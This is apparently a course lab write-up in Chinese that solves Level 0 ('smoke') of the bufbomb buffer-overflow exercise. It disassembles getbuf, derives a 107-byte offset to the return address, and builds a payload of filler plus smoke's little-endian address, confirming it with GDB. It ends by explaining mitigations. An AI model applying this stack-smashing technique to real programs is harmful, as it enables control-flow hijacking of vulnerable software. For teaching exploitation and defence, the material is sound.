# smoke（必做）：怎样让 getbuf 的返回地址跳到 smoke？

[实验五 2.1](../实验五.pdf)的 Level 0 要求 `getbuf` 执行完 `ret` 之后去运行 `smoke` 的代码，而不是回到 `test`。这里只换返回地址，不往栈上放新指令。先读一下[实验五 README](../README.md)的第 0 步；下面的命令都在 `labs/lab05` 目录执行。

## test 本来等着 getbuf 返回到哪里

先把调用者 `test` 反汇编出来：

```sh
objdump -M att --no-show-raw-insn --disassemble=test materials/bufbomb
```

开头和 `getbuf` 调用附近是：

```asm
08049571 <test>:
 8049571: push   %ebp
 8049572: mov    %esp,%ebp
 8049574: sub    $0x18,%esp
 8049577: call   80499c8 <uniqueval>
 804957c: mov    %eax,-0x10(%ebp)
 804957f: call   8049c3e <getbuf>
 8049584: mov    %eax,-0xc(%ebp)
 8049587: call   80499c8 <uniqueval>
```

`push %ebp; mov %esp,%ebp; sub $0x18,%esp` 建立 `test` 自己的栈帧并留出 24 字节局部空间。`call uniqueval` 后，`%eax` 存到 `-0x10(%ebp)` 的 `local`，这是后面复查用的值。接着 `call getbuf` 时，**CPU 会自动把下一条指令的地址 `0x8049584` 压到栈顶**，这就是 `getbuf` 的返回地址。正常返回后，程序回到 `0x8049584`，执行 `mov %eax,-0xc(%ebp)`，把 `getbuf` 的返回值存成 `val`。

所以“让 `getbuf` 返回后不回到 `test`”的意思，就是把栈上这个 `0x8049584` 换掉。

## getbuf 的缓冲区在栈的哪里

```sh
objdump -M att --no-show-raw-insn --disassemble=getbuf materials/bufbomb
```

```asm
08049c3e <getbuf>:
 8049c3e: push   %ebp
 8049c3f: mov    %esp,%ebp
 8049c41: sub    $0x68,%esp
 8049c44: sub    $0xc,%esp
 8049c47: lea    -0x67(%ebp),%eax
 8049c4a: push   %eax
 8049c4b: call   8049709 <Gets>
 8049c50: add    $0x10,%esp
 8049c53: mov    $0x1,%eax
 8049c58: leave
 8049c59: ret
```

`push %ebp` 会把 `test` 的旧 `%ebp` 保存在当前栈顶，`mov %esp,%ebp` 把 `%ebp` 定在保存值的位置。于是 `0(%ebp)` 是旧 `%ebp`，`4(%ebp)` 是返回地址，`8(%ebp)` 是 `test` 传进来的第一个参数。`sub $0x68,%esp` 留出局部空间；`lea -0x67(%ebp),%eax` **只算地址、不读内容**，算出的就是传给 `Gets` 的缓冲区首地址。

`push %eax` 把这个地址作为 `Gets` 的参数压栈。`call Gets` 之后，输入就从 `$ebp-0x67` 开始连续写进去。调用返回后 `add $0x10,%esp` 清掉参数区，`mov $0x1,%eax` 把默认返回值设为 1，最后 `leave` 先做 `mov %ebp,%esp`、再 `pop %ebp`（恢复旧帧指针），而 `ret` 从现在的栈顶——也就是保存的返回地址——取走下一条要执行的指令地址。

从 `$ebp-0x67` 到 `$ebp-1` 是 103 字节的数组，`$ebp` 处是 4 字节的旧 `%ebp`，`$ebp+4` 才是返回地址。所以从缓冲区首字节数到返回地址要经过：

```text
103 字节数组 + 4 字节保存的 %ebp = 0x6b = 107 字节
```

以缓冲区首字节为偏移 0，布局是：

| 偏移 | 内容 |
|---:|---|
| 0–102 | 缓冲区 `buf` 的 103 字节 |
| 103–106 | 保存的旧 `%ebp` |
| 107–110 | 返回地址 |

`Gets` 没有目标长度这个参数：它一个一个地读字节，只在换行（`0xa`）或文件结束（`0xffffffff`）时停止。[实验五 README](../README.md)第 0 步已经看过这一段。既然它不会在 `$ebp+4` 前停下，输入第 108 个字节就会写进返回地址的第一个字节。

## 返回地址应该换成什么

```sh
objdump -M att --no-show-raw-insn --disassemble=smoke materials/bufbomb
```

开头是：

```asm
080493d5 <smoke>:
 80493d5: push   %ebp
 80493d6: mov    %esp,%ebp
 80493d8: sub    $0x8,%esp
 80493db: sub    $0xc,%esp
 80493de: push   $0x804b047
 80493e3: call   8049120 <puts@plt>
 80493e8: add    $0x10,%esp
 80493eb: sub    $0xc,%esp
 80493ee: push   $0x0
 80493f0: call   8049dbb <validate>
 80493f5: add    $0x10,%esp
 80493f8: sub    $0xc,%esp
 80493fb: push   $0x0
 80493fd: call   8049130 <exit@plt>
```

`smoke` 从 `0x080493d5` 开始，它没有从栈上读取参数。它把 `0x804b047` 处的字符串交给 `puts`；在 GDB 里 `x/s 0x804b047` 读出 `"Smoke!: You called smoke()"`。随后它用参数 0 调 `validate`，最后调 `exit(0)`。所以它根本不会返回，这正好方便我们：旧 `%ebp` 被覆盖成 `0x41414141` 也没关系，`smoke` 的 `push %ebp; mov %esp,%ebp` 一开始就会重新建立自己的帧。

这个入口地址按 IA-32 的小端序写进内存是：

```text
0x080493d5 → d5 93 04 08
```

于是，在偏移 0–106 填入 107 个 `0x41`（`A`），偏移 107–110 写 `d5 93 04 08`，就得到本关的输入。`0x41` 只是好写的填充字节；不能填 `0x0a`，因为那是 `Gets` 的终止符。

## 用原程序确认

仓库的 [make_payload.py](make_payload.py) 只是把上面的字节记下来：`b"A" * 107` 后附上 `0x080493D5` 的小端四字节。它只是把已经推出来的字节记下来，不是推导的起点。真正把十六进制文本变成输入字节的是 `materials/hex2raw`：

```sh
make -B build/t01-smoke.hex
materials/hex2raw < build/t01-smoke.hex > /tmp/lab05-smoke.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-smoke.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Smoke!: You called smoke()
VALID
NICE JOB!
exit=0
```

出现 `Smoke!`、`VALID` 和 `NICE JOB!`，说明控制流确实到了 `smoke`。这次进程正常退出，是因为 `smoke` 自己调用了 `exit(0)`，不是因为没发生越界。把返回地址换成无效的 `0xdeadbeef` 而保留 107 字节填充，程序会打印 `Ouch!: You caused a segmentation fault!`。**没有崩溃只能说明这一次走到了某个能继续执行的位置，并不能证明内存安全。**

## 在 GDB 里看返回地址确实变了

在 `call Gets` 之前、返回之后和 `smoke` 入口设断点：

```gdb
set pagination off
break *0x8049c4b
break *0x8049c50
break *0x80493d5
run -u 20241003223 < /tmp/lab05-smoke.raw
x/wx $ebp+4
continue
x/wx $ebp+4
p/x ($ebp+4)-($ebp-0x67)
continue
p/x $eip
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c4b in getbuf ()
0x556833c4 <_reserved+1033156>:	0x08049584
Breakpoint 2, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x080493d5
$1 = 0x6b
Breakpoint 3, 0x080493d5 in smoke ()
$2 = 0x80493d5
```

`0x8049c4b` 停在 `call Gets` 前，`$ebp+4` 还是 `test` 里的下一条指令 `0x08049584`。`0x8049c50` 停在 `Gets` 返回后，同一槽已变成 `0x080493d5`；`p/x` 也确认它离缓冲区起点 `$ebp-0x67` 有 `0x6b` 字节。第三个断点停在 `smoke` 的第一条指令，说明 `leave` 和 `ret` 已经把控制权交出去。`0x556833c4` 是这次运行里的栈地址；换环境可能变化，但 107 字节的帧内偏移和 `smoke` 的入口来自这份 `bufbomb`。这一次的缓冲区首地址是 `0x55683359`（`$ebp-0x67`），后面几关写绝对地址时还要用它。

## 这一关为什么能成立

根因是 `getbuf` 使用没有长度限制的 `Gets`，而它到返回地址只有 107 字节。可以做的防护包括：把 `Gets` 换成 `fgets(buf, sizeof buf, stdin)` 并检查长度；用编译器插入的栈金丝雀在返回前发现返回地址被改写；用 PIE 和 ASLR 让固定地址不可靠。`readelf -W -l materials/bufbomb | grep GNU_STACK` 显示 `GNU_STACK` 是 `RW`，但这一关没有执行栈上的新机器码，只是把 `ret` 指向程序已有的 `smoke`，所以这个设置挡不住它。

[源码](make_payload.py) · [配套说明](../details/t01-smoke.md) · [下一关：fizz](../t02-fizz/README.md) · [实验目录](../README.md)
